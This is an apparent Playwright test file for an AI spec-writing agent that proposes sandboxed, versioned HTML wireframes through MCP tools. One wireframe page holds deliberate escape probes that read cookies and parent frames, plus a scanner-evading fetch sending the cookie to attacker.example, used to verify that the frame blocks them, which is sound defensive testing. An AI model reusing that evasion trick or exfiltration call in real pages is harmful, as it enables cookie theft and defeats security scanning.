/**
 * UX-1: the chat agent's clickable wireframe of a requirement, on the local stack (a fresh organisation per test,
 * SPC-16's `specsTeam`). The chat's answer stays streaming (no runner needs to take it); the test makes the turn's tool
 * calls through the Specs MCP server with the token platform-api hands a turn (`issueInternalAgentToken`, written with
 * the stack's own settings and never printed), as the agent would: `read_skill` for the requirements' writing rules,
 * then `propose_wireframe`.
 *
 * - AC1: for the fixture requirement (greenfield-wireframes' Sign in, three criteria), the agent proposes an embed after
 *   the criteria; Ana sees it in the document, pending in the Suggestions panel, says **Wireframe** and "Version 1", and
 *   its page shows the three states (the empty form with Sign in off, the wrong password message, the welcome) when she
 *   clicks through it with **Interact**. Accepted, the embed line is in the document after the criteria.
 * - AC2: the change ("make the button say Save") is version 2 of the same wireframe, replacing the embed; accepted, the
 *   embed says "Version 2", its page says Save, and the list of versions shows version 1 in the frame by keyboard
 *   without changing the document (a sentence says which version the document has); a reload shows version 2 again. A
 *   Viewer sees version 2 and the list, and no Replace.
 * - AC3: the page's scripts try the app (`document.cookie`, `parent.document`, `top.document`) and the network (a
 *   `fetch` written so the tool's scan does not see it, to the app's API and to another site): each throws or is refused
 *   by the frame's policy, and no request leaves the frame.
 * - By keyboard the list is reached and changed; axe finds nothing serious in the embed; at 320 px its bar wraps inside
 *   the document.
 *
 * UX-2: design references. Ana attaches two screens of another app to her question in the chat box (the fixture's
 * `attachments/*.png`) and sends it; the turn looks at each with `read_chat_attachment` (the image itself, byte for
 * byte, shown to the model; another chat's file is not found), reads the skill (version 2, with its references
 * section), and proposes the sign-in wireframe in the screens' look. Accepted, the frame draws what the rubric reads from
 * the page (`wireframeLayoutOf`): the dark blue top bar with a `[logo]` placeholder above a centred card at most 400
 * pixels wide, on the light slate page; labels above the fields; the teal button as wide as the fields; the light red
 * message above them; and none of the screens' words. The document was open all along: the wireframe's suggestion
 * reaches its Suggestions panel without a reload.
 *
 * Chromium only in the development container.
 */
import { readFileSync } from 'node:fs'
import type { Frame, Page } from '@playwright/test'
import { Client } from '@modelcontextprotocol/sdk/client/index.js'
import { StreamableHTTPClientTransport } from '@modelcontextprotocol/sdk/client/streamableHttp.js'
import { platformScript } from '../support/admin.ts'
import { expectNoSeriousViolations } from '../support/axe.ts'
import type { ScriptedModel } from '../support/fixtures.ts'
import { gate } from '../support/scripted.ts'
import { en } from '../support/session-checks.ts'
import { originOf, stack } from '../support/stack.ts'
import { editorContent, editorSpec, openDocument, seedDocument, storedMarkdown, untilStored } from './support/spec-editor.ts'
import { clientOf, expect, test, userIdOf, type SpecsTeam } from './support/specs-fixtures.ts'
import { WIREFRAME_SCENARIO, wireframeColoursMatched, wireframeLayoutMisses, wireframeLayoutOf } from '@nexgile/spec-model/skills/rubric-checks'

const ANA = 'editor@acme.test'
const VIC = 'viewer@acme.test'
const APP = originOf(stack.web)

/** The fixture requirement the skill's harness test uses too. */
const REQUIREMENTS = readFileSync(new URL('../../../../infra/dev/fixtures/specs-projects/greenfield-wireframes/specs/sign-in/requirements.md', import.meta.url), 'utf8')
const LAST_CRITERION = 'at its top.'

/**
 * The wireframe: the three states of Requirement 1 (Sign in turned off until both fields hold text; a wrong password
 * keeps the email, empties the password and says so; the right one welcomes the member), and the probes of WEB-13's
 * escape page. The fetch is reached through a computed name, so `htmlNetworkReaches` does not see it and the tool stores
 * the page: the frame alone must stop it.
 */
function signInPage(button: string): string {
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Sign in</title>
<style>
  body { margin: 0; padding: 16px; font: 16px/1.5 system-ui, sans-serif; }
  .state { display: none; } .state.on { display: block; }
  label { display: block; margin: 8px 0; } button[disabled] { opacity: .5; }
  [role="alert"] { color: #a00; }
</style>
<script>
  var results = { refused: [] };
  function publish() { document.documentElement.dataset.results = JSON.stringify(results); }
  function probe(name, run) {
    try { results[name] = 'allowed: ' + String(run()).slice(0, 60); } catch (error) { results[name] = error && error.name ? error.name : String(error); }
    publish();
  }
  document.addEventListener('securitypolicyviolation', function (event) { results.refused.push(event.effectiveDirective + ' ' + event.blockedURI); publish(); });
</script>
</head>
<body>
<main>
  <section id="empty" class="state on" aria-label="Empty form">
    <h1>Sign in</h1>
    <p id="error" role="alert" hidden>The email or password is wrong.</p>
    <label>Email <input id="email" type="email"></label>
    <label>Password <input id="password" type="password"></label>
    <button id="go" type="button" disabled>${button}</button>
  </section>
  <section id="home" class="state" aria-label="Signed in"><h1>Welcome back, Ada</h1></section>
</main>
<script>
  var email = document.getElementById('email'), password = document.getElementById('password'), go = document.getElementById('go');
  function check() { go.disabled = !(email.value && password.value); }
  email.addEventListener('input', check); password.addEventListener('input', check);
  go.addEventListener('click', function () {
    if (password.value === 'right') { document.getElementById('empty').classList.remove('on'); document.getElementById('home').classList.add('on'); return; }
    password.value = ''; check(); document.getElementById('error').hidden = false;
  });
  probe('cookie', function () { return document.cookie; });
  probe('parentDocument', function () { return parent.document.title; });
  probe('topDocument', function () { return top.document.title; });
  var call = window['fe' + 'tch'], pending = 2;
  function fetched(name, outcome) { results[name] = outcome; publish(); if (--pending === 0) { results.done = true; publish(); } }
  call('${APP}/api/v1/me', { credentials: 'include' }).then(function (r) { fetched('fetchApp', 'answered ' + r.status); }, function (e) { fetched('fetchApp', e.name); });
  call('https://attacker.example/steal?c=' + encodeURIComponent(String(results.cookie))).then(function (r) { fetched('fetchOther', 'answered ' + r.status); }, function (e) { fetched('fetchOther', e.name); });
</script>
</body>
</html>
`
}

/** What the frame's policy and sandbox make the browser log; the probes cause them on purpose. */
const PROBE_ERRORS = /Content Security Policy|Refused to connect|Failed to fetch|SecurityError|Blocked a frame|sandboxed|frames\/frame\.html|access control checks|attacker\.example/i

const embed = (page: Page) => editorContent(page).locator('[data-spec-embed="prototype"]')
const chip = (page: Page) => embed(page).locator('[data-embed-version]')
const versions = (page: Page) => embed(page).locator('[data-embed-versions]')
const pendingItems = (page: Page) => page.locator('[data-suggestions-panel] [data-suggestion-id]').filter({ has: page.locator('[data-suggestion-accept]') })

/** The organisation's shared AI connection, which a question needs (the answer here never reaches the model). */
async function shareConnection(team: SpecsTeam, model: Pick<ScriptedModel, 'baseUrl' | 'model'>): Promise<void> {
  const client = clientOf(team)
  await client.call('ai.connections.create', {
    params: { orgId: team.orgId },
    body: { slug: 'scripted', name: 'Scripted model', presetId: 'custom', providerType: 'pi_compat', baseUrl: model.baseUrl, models: [model.model], defaultModel: model.model, apiKey: 'e2e-fake-model-key', workspaceScope: 'all' },
  })
  const { policy } = await client.call('ai.policy.get', { params: { orgId: team.orgId } })
  await client.call('ai.policy.put', {
    params: { orgId: team.orgId },
    body: { expectedVersion: policy.version, allowedModels: policy.allowedModels, allowedMcpServers: policy.allowedMcpServers, defaultPermissionMode: policy.defaultPermissionMode, allowWorkspaceConnections: policy.allowWorkspaceConnections, defaultConnectionSlug: 'scripted' },
  })
}

/** A chat of `email` with one question asked, and its streaming answer's id. */
async function askedChat(team: SpecsTeam, email: string, projectId: string, text: string): Promise<{ chatId: string; messageId: string }> {
  const client = clientOf(team, team.people[email]!)
  const { chat } = await client.call('specs.agentChats.create', { params: { orgId: team.orgId, projectId }, body: {} }, { idempotencyKey: crypto.randomUUID() })
  await client.call('specs.agentChats.send', { params: { orgId: team.orgId, chatId: chat.id }, body: { text } }, { idempotencyKey: crypto.randomUUID() })
  let messageId = ''
  await expect
    .poll(async () => {
      const detail = await client.call('specs.agentChats.get', { params: { orgId: team.orgId, chatId: chat.id } })
      const answer = detail.messages.find((m) => m.role === 'agent' && m.status === 'streaming')
      messageId = answer?.id ?? ''
      return messageId !== ''
    }, { timeout: 15_000 })
    .toBe(true)
  return { chatId: chat.id, messageId }
}

/** The token platform-api hands the runner for the turn, made with the stack's own settings (never printed). */
async function turnToken(input: { userId: string; orgId: string; projectId: string; chatId: string; messageId: string }): Promise<string> {
  const code = [
    "import { loadConfig } from './src/config.ts'",
    "import { connectDatabase } from './src/database.ts'",
    "import { issueInternalAgentToken } from './src/modules/oauth/internal-agent.ts'",
    'const db = await connectDatabase(loadConfig(process.env))',
    `const input = ${JSON.stringify(input)}`,
    "const t = await issueInternalAgentToken(db, { userId: input.userId, orgId: input.orgId, projectId: input.projectId, scopes: ['specs:read', 'specs:write'], ttlSeconds: 900, now: new Date(), turn: { chatId: input.chatId, messageId: input.messageId } })",
    'await db.close()',
    'console.log(JSON.stringify({ token: t.accessToken }))',
  ].join('\n')
  const out = await platformScript(['-e', code])
  return (JSON.parse(out.trim().split('\n').at(-1)!) as { token: string }).token
}

interface ToolAnswer {
  isError?: boolean
  // biome-ignore lint/suspicious/noExplicitAny: each call reads its own tool's fields
  structuredContent?: any
}

/** The turn's MCP client, as the runner connects it. */
async function turnClient(token: string): Promise<Client> {
  const client = new Client({ name: 'nexgile-specs-agent', version: '1' })
  await client.connect(new StreamableHTTPClientTransport(new URL('/mcp', stack.web), { requestInit: { headers: { Authorization: `Bearer ${token}` } } }))
  return client
}

const callTool = async (client: Client, name: string, args: Record<string, unknown>): Promise<ToolAnswer> => (await client.callTool({ name, arguments: args })) as ToolAnswer

/** The prototype's frame (on the frames origin), once its page has loaded with `button`. */
async function wireframeFrame(page: Page, button: string): Promise<Frame> {
  const element = await embed(page).locator('iframe[data-embed-frame]').elementHandle({ timeout: 30_000 })
  await expect.poll(async () => (await element!.contentFrame())?.url() ?? '', { timeout: 15_000 }).toContain('/frame.html')
  const frame = (await element!.contentFrame())!
  await expect(frame.locator('#go')).toHaveText(button, { timeout: 15_000 })
  return frame
}

test('UX-1: the agent proposes a wireframe of the requirement beside its criteria; accepted, it clicks through three states; a change is version 2 with version 1 kept; the page reaches neither the app nor the network', async ({ browser, specsTeam, scriptedModel }) => {
  test.setTimeout(300_000)
  // the answer stays streaming: should a runner take the question, the model holds it until the test ends
  const held = gate()
  const model = await scriptedModel(() => ({ content: 'ok', holdUntil: held.promise }), { reply: 'ok' })
  try {
    const team = await specsTeam(browser, [{ email: ANA, orgRole: 'editor' }, { email: VIC, orgRole: 'viewer' }])
    await shareConnection(team, model)
    const target = await editorSpec(team, { [ANA]: 'editor', [VIC]: 'viewer' }, 'WF')
    const documentId = target.documents.requirements!
    await seedDocument(team, documentId, REQUIREMENTS)
    const ana = team.people[ANA]!
    ana.consoleGuard.allow(PROBE_ERRORS)
    team.people[VIC]!.consoleGuard.allow(PROBE_ERRORS)
    const fromFrames: string[] = []
    ana.page.on('request', (request) => {
      if (request.frame() !== ana.page.mainFrame()) fromFrames.push(request.url())
    })

    // the turn: the writing rules of requirements, then the wireframe after the last criterion of Requirement 1
    const turn = await askedChat(team, ANA, target.project.id, 'Make a clickable wireframe of Requirement 1.')
    const token = await turnToken({ userId: userIdOf(team, ANA), orgId: team.orgId, projectId: target.project.id, ...turn })
    const mcp = await turnClient(token)
    let v1: ToolAnswer
    try {
      expect((await mcp.listTools()).tools.map((t) => t.name)).toContain('propose_wireframe')
      expect((await callTool(mcp, 'read_skill', { project: 'WF', skill: 'requirements-writing-rules' })).isError ?? false).toBe(false)
      v1 = await callTool(mcp, 'propose_wireframe', { document: documentId, quote: { exact: LAST_CRITERION }, label: 'Sign-in page', html: signInPage('Sign in'), note: 'The three states of Requirement 1' })
    } finally {
      await mcp.close()
    }
    expect(v1.isError ? v1.structuredContent : null).toBeNull()
    expect(v1.structuredContent.wireframe).toMatchObject({ version: 1 })
    const first = v1.structuredContent.wireframe.attachment.id as string

    // AC1: pending in the document and in the panel; the text holds no embed yet
    await openDocument(ana.page, team, target, 'requirements')
    expect(await storedMarkdown(team, documentId)).not.toContain('{embed}')
    await expect(embed(ana.page)).toHaveCount(1, { timeout: 30_000 })
    await expect(embed(ana.page).locator('.spec-embed__kind')).toHaveText(en('specs.editor.embeds.wireframe'))
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 1 }))
    await expect(versions(ana.page)).toBeHidden()
    await ana.page.locator('[data-side-panel-tab="suggestions"]').click()
    await expect(pendingItems(ana.page)).toHaveCount(1)
    await expect(pendingItems(ana.page)).toHaveAttribute('data-suggestion-id', v1.structuredContent.suggestion.id)

    // the three states, clicked through with Interact
    const frame = await wireframeFrame(ana.page, 'Sign in')
    await expect(frame.locator('#go')).toBeDisabled()
    await embed(ana.page).locator('[data-embed-interact]').click()
    await frame.locator('#email').fill('ada@example.test')
    await frame.locator('#password').fill('wrong')
    await expect(frame.locator('#go')).toBeEnabled()
    await frame.locator('#go').click()
    await expect(frame.locator('#error')).toHaveText('The email or password is wrong.')
    await expect(frame.locator('#email')).toHaveValue('ada@example.test')
    await expect(frame.locator('#password')).toHaveValue('')
    await frame.locator('#password').fill('right')
    await frame.locator('#go').click()
    await expect(frame.locator('#home')).toHaveText('Welcome back, Ada')

    // AC3: nothing of the app, nothing of the network
    const root = frame.locator('html')
    await expect(root).toHaveAttribute('data-results', /"done":true/, { timeout: 15_000 })
    const results = JSON.parse((await root.getAttribute('data-results'))!) as Record<string, unknown> & { refused: string[] }
    console.log(`[ux-1] the wireframe's probes: ${JSON.stringify(results)}`)
    expect(results.cookie).toBe('SecurityError')
    expect(results.parentDocument).toBe('SecurityError')
    expect(results.topDocument).toBe('SecurityError')
    expect(results.fetchApp).toBe('TypeError')
    expect(results.fetchOther).toBe('TypeError')
    expect(results.refused).toEqual(expect.arrayContaining([`connect-src ${APP}/api/v1/me`]))
    expect(results.refused.some((r) => r.startsWith('connect-src https://attacker.example'))).toBe(true)
    expect(fromFrames.filter((u) => u.includes('/api/') || u.includes('attacker.example'))).toEqual([])

    // accepted: the embed line is in the document after the criteria, before Requirement 2
    await pendingItems(ana.page).first().locator('[data-suggestion-accept]').click()
    const accepted = await untilStored(team, documentId, (md) => md.includes(`/attachments/${first}){embed}`), 'the embed of version 1')
    expect(accepted.indexOf(`/attachments/${first}){embed}`)).toBeGreaterThan(accepted.indexOf(LAST_CRITERION))
    expect(accepted.indexOf(`/attachments/${first}){embed}`)).toBeLessThan(accepted.indexOf('### Requirement 2'))
    expect(accepted).toContain(`[Sign-in page](/api/v1/orgs/${team.orgId}/attachments/${first}){embed}`)

    // AC2: the change in the same chat is version 2 of the same wireframe
    const again = await turnClient(token)
    let v2: ToolAnswer
    try {
      v2 = await callTool(again, 'propose_wireframe', { document: documentId, wireframe: first, label: 'Sign-in page', html: signInPage('Save'), note: 'The button says Save, as asked' })
    } finally {
      await again.close()
    }
    expect(v2.isError ? v2.structuredContent : null).toBeNull()
    expect(v2.structuredContent.wireframe).toMatchObject({ id: v1.structuredContent.wireframe.id, version: 2 })
    const second = v2.structuredContent.wireframe.attachment.id as string
    await expect(pendingItems(ana.page)).toHaveCount(1, { timeout: 15_000 })
    await pendingItems(ana.page).first().locator('[data-suggestion-accept]').click()
    const replaced = await untilStored(team, documentId, (md) => md.includes(`/attachments/${second}){embed}`), 'the embed of version 2')
    expect(replaced).not.toContain(`/attachments/${first}){embed}`)
    expect(replaced.match(/\{embed\}/g)).toHaveLength(1)
    await expect(embed(ana.page)).toHaveCount(1, { timeout: 15_000 })
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 2 }), { timeout: 15_000 })
    await wireframeFrame(ana.page, 'Save')

    // the earlier version by keyboard: shown in the frame, the document unchanged; then back
    await expect(versions(ana.page)).toBeVisible()
    await expect(versions(ana.page).locator('option')).toHaveText([en('specs.editor.embeds.versionInDocument', { version: 2 }), en('specs.editor.embeds.version', { version: 1 })])
    await versions(ana.page).focus()
    await ana.page.keyboard.press('ArrowDown')
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 1 }))
    await expect(chip(ana.page)).toHaveAttribute('data-embed-earlier', '')
    await expect(embed(ana.page).locator('[data-embed-version-note]')).toHaveText(en('specs.editor.embeds.earlierShown', { shown: 1, version: 2 }))
    await wireframeFrame(ana.page, 'Sign in')
    expect(await storedMarkdown(team, documentId)).toContain(`/attachments/${second}){embed}`)
    await expectNoSeriousViolations(ana.page, { include: '[data-spec-embed]' })
    await ana.page.keyboard.press('ArrowUp')
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 2 }))
    await expect(embed(ana.page).locator('[data-embed-version-note]')).toBeHidden()
    await wireframeFrame(ana.page, 'Save')

    // a reload shows the document's version; at 320 px the bar wraps inside the document
    await versions(ana.page).selectOption(first)
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 1 }))
    await ana.page.reload()
    await expect(chip(ana.page)).toHaveText(en('specs.editor.embeds.version', { version: 2 }), { timeout: 30_000 })
    await ana.page.setViewportSize({ width: 320, height: 800 })
    await expect(versions(ana.page)).toBeVisible()
    const fits = await embed(ana.page).evaluate((el) => {
      const box = el.getBoundingClientRect()
      return [...el.querySelectorAll('.spec-embed__bar > *')].every((child) => (child as HTMLElement).hidden || child.getBoundingClientRect().right <= box.right + 1)
    })
    expect(fits).toBe(true)

    // a Viewer sees version 2 and the list, and no Replace
    const vic = team.people[VIC]!.page
    await openDocument(vic, team, target, 'requirements')
    await expect(chip(vic)).toHaveText(en('specs.editor.embeds.version', { version: 2 }), { timeout: 30_000 })
    await expect(versions(vic)).toBeVisible()
    await expect(embed(vic).locator('[data-embed-replace]')).toBeHidden()
    await wireframeFrame(vic, 'Save')
  } finally {
    held.open()
  }
})

/** UX-2: the fixture's two screens of another app (the skill's harness attaches the same files). */
const SCREENS = WIREFRAME_SCENARIO.references.screens.map((name) => ({ name, mimeType: 'image/png', buffer: readFileSync(new URL(`../../../../infra/dev/fixtures/specs-projects/greenfield-wireframes/attachments/${name}`, import.meta.url)) }))

/** UX-2: the sign-in page in the screens' look (as the harness's run proposes it): their bar, card, fields, button and banner; their words left out. */
function referencedPage(): string {
  return `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Wireframe: Sign in</title>
<style>*{box-sizing:border-box}
body{margin:0;background:#dde3ea;font-family:system-ui;color:#111827}
.states{display:flex;flex-wrap:wrap;gap:8px;padding:8px 16px}
.bar{background:#1f3a5f;color:#fff;height:56px;display:flex;align-items:center;justify-content:space-between;padding:0 16px}
.logo{background:#d1d5db;color:#1f2937;padding:4px 8px;border-radius:4px}
.card{background:#fff;max-width:400px;margin:24px auto;padding:24px;border-radius:12px;box-shadow:0 1px 3px rgba(0,0,0,.12)}
h1{font-size:22px;font-weight:600;margin:0 0 16px}
label{display:block;font-size:14px;font-weight:500;color:#374151;margin:0 0 6px}
input{display:block;width:100%;height:44px;border:1px solid #d1d5db;border-radius:8px;padding:0 12px;margin:0 0 16px;font-size:16px}
.primary{width:100%;height:48px;margin-top:8px;border:0;border-radius:8px;background:#0f766e;color:#fff;font-size:16px;font-weight:600}
.primary:disabled{background:#6b7280}
.banner{background:#fee2e2;border-left:4px solid #b91c1c;color:#7f1d1d;padding:12px;border-radius:8px;margin:0 0 16px}
[hidden]{display:none}
button:focus,input:focus{outline:3px solid #1f3a5f;outline-offset:2px}</style></head>
<body>
<nav class="states" aria-label="States"><button data-go="form">State: empty form</button><button data-go="error">State: wrong password</button><button data-go="home">State: signed in</button></nav>
<header class="bar"><span class="logo">[logo]</span><span aria-hidden="true">[menu]</span></header>
<main class="card">
<section data-state="form"><h1>Sign in</h1><p id="error" class="banner" role="alert" hidden>The email or password is wrong.</p>
<label for="email">Email</label><input id="email" type="email"><label for="password">Password</label><input id="password" type="password">
<button id="go" class="primary" disabled>Sign in</button></section>
<section data-state="home" hidden><h1>Welcome back, [first name]</h1></section>
</main>
<script>
const $ = (s) => document.querySelector(s)
const show = (state) => { $('[data-state="form"]').hidden = state === 'home'; $('[data-state="home"]').hidden = state !== 'home'; $('#error').hidden = state !== 'error'; if (state === 'error') $('#password').value = '' }
document.querySelectorAll('[data-go]').forEach((b) => b.addEventListener('click', () => show(b.dataset.go)))
const fill = () => { $('#go').disabled = !($('#email').value && $('#password').value) }
$('#email').addEventListener('input', fill); $('#password').addEventListener('input', fill)
$('#go').addEventListener('click', () => show($('#password').value === 'right' ? 'home' : 'error'))
</script></body></html>`
}

test('UX-2: with two screens attached in the chat box, the turn looks at both and the accepted wireframe draws their layout and colours, never their words', async ({ browser, specsTeam, scriptedModel }) => {
  test.setTimeout(300_000)
  const held = gate()
  const model = await scriptedModel(() => ({ content: 'ok', holdUntil: held.promise }), { reply: 'ok' })
  try {
    const team = await specsTeam(browser, [{ email: ANA, orgRole: 'editor' }])
    await shareConnection(team, model)
    const target = await editorSpec(team, { [ANA]: 'editor' }, 'WR')
    const documentId = target.documents.requirements!
    await seedDocument(team, documentId, REQUIREMENTS)
    const ana = team.people[ANA]!
    await ana.page.setViewportSize({ width: 1440, height: 900 })

    // the question, with the two screens attached in the chat box
    const question = 'Wireframe this requirement. Follow the look of these two screens of our reading app.'
    await openDocument(ana.page, team, target, 'requirements')
    const drawer = ana.page.locator('[data-agent-drawer]')
    await ana.page.locator('[data-agent-drawer-toggle]').click()
    await expect(drawer.locator('[data-chat-question]')).toBeFocused()
    await drawer.locator('[data-chat-question]').fill(question)
    await drawer.locator('[data-chat-file-input]').setInputFiles(SCREENS)
    await expect(drawer.locator('[data-chat-chips] [data-chat-file="ready"]')).toHaveCount(2, { timeout: 90_000 })
    await drawer.locator('[data-chat-send]').click()
    await expect(drawer.locator('[data-chat-message="person"]').last()).toContainText(question)

    // the chat, its question's files and its streaming answer
    const client = clientOf(team, ana)
    let turn = { chatId: '', messageId: '' }
    let files: Array<{ id: string; name: string }> = []
    await expect
      .poll(async () => {
        const [chat] = (await client.call('specs.agentChats.list', { params: { orgId: team.orgId, projectId: target.project.id }, query: {} })).items
        if (!chat) return false
        const detail = await client.call('specs.agentChats.get', { params: { orgId: team.orgId, chatId: chat.id } })
        const answer = detail.messages.find((m) => m.role === 'agent' && m.status === 'streaming')
        files = detail.messages.find((m) => m.role === 'person')?.attachments?.map((a) => ({ id: a.id, name: a.name })) ?? []
        turn = { chatId: chat.id, messageId: answer?.id ?? '' }
        return turn.messageId !== '' && files.length === 2
      }, { timeout: 30_000 })
      .toBe(true)
    expect(files.map((f) => f.name).sort()).toEqual([...WIREFRAME_SCENARIO.references.screens].sort())

    const token = await turnToken({ userId: userIdOf(team, ANA), orgId: team.orgId, projectId: target.project.id, ...turn })
    const mcp = await turnClient(token)
    let proposed: ToolAnswer
    try {
      // each screen is shown to the model as the image itself
      for (const screen of SCREENS) {
        const id = files.find((f) => f.name === screen.name)!.id
        const answer = (await mcp.callTool({ name: 'read_chat_attachment', arguments: { attachmentId: id } })) as ToolAnswer & { content: Array<{ type: string; mimeType?: string; data?: string }> }
        expect(answer.isError ? answer.structuredContent : null).toBeNull()
        expect(answer.structuredContent).toMatchObject({ name: screen.name, contentType: 'image/png', width: 390, height: 640, text: null, shown: true, notShown: null })
        const image = answer.content.find((c) => c.type === 'image')
        expect(image?.mimeType).toBe('image/png')
        expect(Buffer.from(image!.data!, 'base64').equals(screen.buffer)).toBe(true)
      }
      // a file that is not this chat's is not found
      const stranger = await callTool(mcp, 'read_chat_attachment', { attachmentId: crypto.randomUUID() })
      expect([stranger.isError, stranger.structuredContent?.code]).toEqual([true, 'not_found'])
      // the project's copy of the skill is version 2, with its references section
      const skill = await callTool(mcp, 'read_skill', { project: 'WR', skill: 'wireframe-requirement' })
      expect(skill.structuredContent.instructions).toContain('## 2. Follow the references, when there are any')
      expect((await callTool(mcp, 'read_skill', { project: 'WR', skill: 'requirements-writing-rules' })).isError ?? false).toBe(false)
      proposed = await callTool(mcp, 'propose_wireframe', { document: documentId, quote: { exact: LAST_CRITERION }, label: 'Wireframe: Sign in', html: referencedPage(), note: 'The three states of Requirement 1, in the look of the two screens.' })
    } finally {
      await mcp.close()
    }
    expect(proposed.isError ? proposed.structuredContent : null).toBeNull()
    const attachmentId = proposed.structuredContent.wireframe.attachment.id as string

    // the rubric's reading of the page: every fact of the screens' layout, their four colours, none of their words
    const layout = wireframeLayoutOf(referencedPage(), WIREFRAME_SCENARIO.states.error)
    expect(wireframeLayoutMisses(layout)).toEqual([])
    expect(wireframeColoursMatched(layout, WIREFRAME_SCENARIO.references.colours)).toEqual(['bar', 'button', 'page', 'message'])

    // accepted, the frame draws the same: in the editor, by its geometry and computed colours
    // the page was open all along: the embed and its suggestion arrive without a reload (the panel reads the record of a
    // block suggested whole, marks-view.ts)
    await ana.page.locator('[data-side-panel-tab="suggestions"]').click()
    await expect(embed(ana.page)).toHaveCount(1, { timeout: 15_000 })
    await expect(pendingItems(ana.page)).toHaveCount(1, { timeout: 15_000 })
    await expect(pendingItems(ana.page)).toHaveAttribute('data-suggestion-id', proposed.structuredContent.suggestion.id)
    await pendingItems(ana.page).first().locator('[data-suggestion-accept]').click()
    await untilStored(team, documentId, (md) => md.includes(`/attachments/${attachmentId}){embed}`), 'the embed of the wireframe')
    const frame = await wireframeFrame(ana.page, 'Sign in')
    await embed(ana.page).locator('[data-embed-interact]').click()
    await frame.locator('#email').fill('ana@example.test')
    await frame.locator('#password').fill('wrong')
    await expect(frame.locator('#go')).toBeEnabled()
    const look = () =>
      frame.evaluate(() => {
        const box = (s: string) => document.querySelector(s)!.getBoundingClientRect()
        const colour = (s: string) => getComputedStyle(document.querySelector(s)!).backgroundColor
        const card = box('.card')
        return {
          bar: colour('header'),
          page: colour('body'),
          button: colour('#go'),
          message: colour('#error'),
          barAboveCard: box('header').bottom <= card.top,
          cardWidth: Math.round(card.width),
          centred: Math.abs(card.left - (document.documentElement.clientWidth - card.right)) <= 2,
          labelsAbove: box('label[for="email"]').bottom <= box('#email').top && box('label[for="password"]').bottom <= box('#password').top,
          buttonAsWide: Math.abs(box('#go').width - box('#email').width) <= 1,
          messageAbove: box('#error').height === 0 || box('#error').bottom <= box('#email').top,
          logo: document.querySelector('header')!.textContent,
          text: document.body.innerText,
        }
      })
    const before = await look()
    expect(before).toMatchObject({ bar: 'rgb(31, 58, 95)', page: 'rgb(221, 227, 234)', button: 'rgb(15, 118, 110)', barAboveCard: true, centred: true, labelsAbove: true, buttonAsWide: true })
    expect(before.cardWidth).toBeLessThanOrEqual(400)
    expect(before.logo).toContain('[logo]')
    // the wrong password: the light red message sits above the fields
    await frame.locator('#go').click()
    await expect(frame.locator('#error')).toBeVisible()
    const after = await look()
    expect(after).toMatchObject({ message: 'rgb(254, 226, 226)', messageAbove: true })
    for (const word of WIREFRAME_SCENARIO.references.words) expect(after.text.toLowerCase()).not.toContain(word.toLowerCase())
    await expectNoSeriousViolations(ana.page, { include: '[data-spec-embed]' })
  } finally {
    held.open()
  }
})
